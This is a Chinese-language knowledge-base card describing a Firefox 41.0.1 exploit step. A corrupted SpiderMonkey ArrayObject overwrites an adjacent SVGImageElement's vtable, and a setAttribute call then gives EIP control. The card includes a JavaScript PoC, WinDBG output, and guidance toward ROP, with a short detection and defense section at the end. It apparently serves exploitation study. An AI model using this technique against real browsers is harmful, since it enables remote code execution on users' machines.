---
id: binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-overwrite-eip-control
title: 越界 ArrayObject 写相邻 DOM 对象虚表得 EIP 控制：vftable 指针设为 obj_addr - 0x1f4 + 4 并在 +4 写 0x41424344，再对所有喷洒对象调 setAttribute 触发虚调用跳到 0x41424344
type: scenario
domain: binary
path: binary/pwn/browser
technique: firefox-oob-arrayobject-vftable-overwrite-eip-control
tags:
- pwn
- browser
- firefox
- spidermonkey
- vtable
- eip-control
- oob
- control-flow-hijack
- arrayobject
- javascript
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1444
  verified_at: '2026-12-21T00:07:47+08:00'
  notes: 已对照原文核对：deref_addr = obj_addr - 0x1f4 + 4 = 0x15b11210、高 dword 写 0x41424344、对所有喷洒对象 setAttribute 触发虚调用 eip=41424344（WinDBG eax=15b11210）均与原文一致；无受影响版本声明，未设。重跑 dedup：与 self-pointer-leak 卡互呈 likely_duplicate 为启发式（tag_overlap 0.6154 + cos 0.913，文本重叠低），读写两种原语不同，均保留。卡内无比赛/会议/作者/团队名。
url: /docs/binary/pwn/browser/binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-overwrite-eip-control/
draft: false
kb_aliases:
- vtable 覆写控制 EIP
- SVGImageElement 虚表劫持
- setAttribute 触发虚调用
- 伪 vtable 相对寻址
- 0x41424344 EIP
- Firefox vftable hijack
- deref_addr = obj_addr - 0x1f4 + 4
---

## 一句话结论

被改坏 length 的 ArrayObject 同样能越界写：利用泄漏到的 `obj_addr`（相邻 SVGImageElement 的地址）与 xul 基址，用一次 8 字节 double 写覆盖该对象前 8 字节 —— 低 dword 写 `deref_addr = obj_addr - 0x1f4 + 4` 作为伪 vftable 指针，高 dword 写 `0x41424344`；随后对该对象（不知道哪只被改坏，就对所有喷洒对象）调用虚方法 `setAttribute`，引擎取 `[vftable + 0x1f4]` 恰好读到 `obj_addr + 4` 里的 `0x41424344`，控制流跳到 0x41424344（WinDBG: eip=41424344），EIP 受控；之后配合已知 xul 基址做 ROP。

## 原理

- **C++ DOM 对象的虚调用**：对象首 dword 是 vftable 指针，调用虚方法时读取 `*(vftable + slot_offset)` 作为函数地址再 `call`。SVGImageElement 的 `setAttribute` 在 41.0.1 的槽偏移是 0x1f4（随版本/方法变化）。
- **伪 vtable 相对寻址**：把 vftable 指针改到 `obj_addr - 0x1f4 + 4`，则 `vtable + 0x1f4 = obj_addr + 4`。而 `obj_addr + 4` 正是同一 8 字节写的高 dword（0x41424344）——一次写入同时摆好“表指针”和“表项值”。
- **构造 8 字节值**：原文 `hex_to_bytes(target_eip + deref_addr.toString(16))`（target_eip = "41424344" 在前），再由 `bytes_to_double` 变成 double，写入 `container[pwned_index][30]`；写后内存为 `15b11400  15b11210 41424344 ...`，即 vftable=0x15b11210（= 0x15b11400 - 0x1f4 + 4）、+4 处=0x41424344。
- **为什么对全部对象调用**：溢出改坏的是哪一只 SVGImageElement 事先不知道（原文溢出是逐个对象触发的），所以写完后 `for (i = 0; i < spray_size; i += 2) container[i].setAttribute("height", "100")`，被改坏的那只触发虚调用即命中。
- **为什么 0x41424344 只是标记**：它是可辨识的测试值，证明 EIP 可控；实战中把高 dword 换成栈迁移 gadget 或 ROP 链入口（xul.dll 含 SpiderMonkey + Gecko 全量代码，gadget 充足）。
- **WinDBG 实证**：`eax=15b11210 ... eip=41424344`，异常处 `41424344 je 41424346`。

## 触发条件

- 已有 pwned ArrayObject 与相邻 0x100 DOM 对象（堆风水卡），并已泄漏 obj_addr（自指针）与 xul 基址（泄漏卡）。
- 该 DOM 类有可从 JS 调用的虚方法（原文用 SVGImageElement 的 setAttribute），且版本槽偏移已知（原文 0x1f4，41.0.1 特定）。
- 还需要能接管后续执行的手段（已知 xul 基址后找 ROP gadget / 写伪 vtable 到可控内存）。

## 利用步骤

1. 取泄漏结果：`obj_addr = parseInt(val_hex[0], 16)`（样例 0x15b11400）。
2. 计算 `deref_addr = obj_addr - 0x1f4 + 0x4`（样例 0x15b11210）。
3. 构造 8 字节：低 dword = deref_addr，高 dword = target_eip（0x41424344）；转 double 写入 `container[pwned_index][30]`。
4. 遍历所有喷洒的 SVGImageElement 调 `setAttribute("height", "100")`。
5. 被改坏对象虚调用跳到 0x41424344，EIP 受控；用 xul_base 构造 ROP（栈迁移 + gadget）。

## PoC

```js
var obj_addr = parseInt(val_hex[0], 16);     // 泄漏卡得到的 SVGImageElement 地址
var deref_addr = obj_addr - 0x1f4 + 0x4;     // 41.0.1 specific（setAttribute 的 vtable 槽偏移）
var target_eip = "41424344";

var write_val_bytes = hex_to_bytes(target_eip + deref_addr.toString(16));
var write_val_double = bytes_to_double(write_val_bytes);
container[pwned_index][30] = write_val_double;

log("[*] calling a method of the corrupted SVGImageElement object");
for (var i = 0; i < spray_size; i += 2) {
    container[i].setAttribute("height", "100");
}
```

写后对象头部与 WinDBG 命中：

```
15b11400  15b11210 41424344 1a590ea0 00000000   ; vftable=obj_addr-0x1f0，+4 为 0x41424344
...
eax=15b11210 ... eip=41424344
41424344 je 41424346
```

## 变体与关联

- 前置：[[binary-pwn-browser-firefox-jemalloc-hole-punch-dom-reclaim-arrayobject-metadata-oob]]、[[binary-pwn-browser-firefox-oob-arrayobject-dom-vftable-self-pointer-leak]]。
- 其他浏览器内控制流接管思路（不同引擎）：[[binary-pwn-browser-v8-retn-sled-stack-rop-mprotect-shellcode]]、[[binary-pwn-browser-ie-cve-2013-2551-vml-dashstyle-length-overflow-oob-rw-vftable-hijack]]。
- 变体：槽偏移随方法/版本变化（原文强调必须在泄漏的 obj_addr 上加减对应值）；伪 vtable 也可放到任意已知地址的可控内存（如 Uint32Array 内容、伪字符串所在 region），只要 `vtable + slot_offset` 指向想要的函数地址。
- 对 UAF 类漏洞（原文 5.6 一笔带过）：用 Uint32Array 回收被释放对象的 jemalloc region，再以伪对象覆盖相邻 ArrayObject metadata；同样是伪对象/虚表思路。

## 检测与防御

- 现代浏览器启用 CFG（控制流防护）与 C++ vtable 校验、沙箱与站点隔离，提高虚表劫持与 ROP 的代价。
- 检测：崩溃时 eip 落在非模块地址（如 0x41424344 这类重复图案）；对象首 dword 指向堆内而非模块地址；短时间大量 `setAttribute` 调用。
- 防御：修复 DOM 对象的溢出/UAF；对虚表指针做完整性校验、堆隔离；保持浏览器和安全更新。
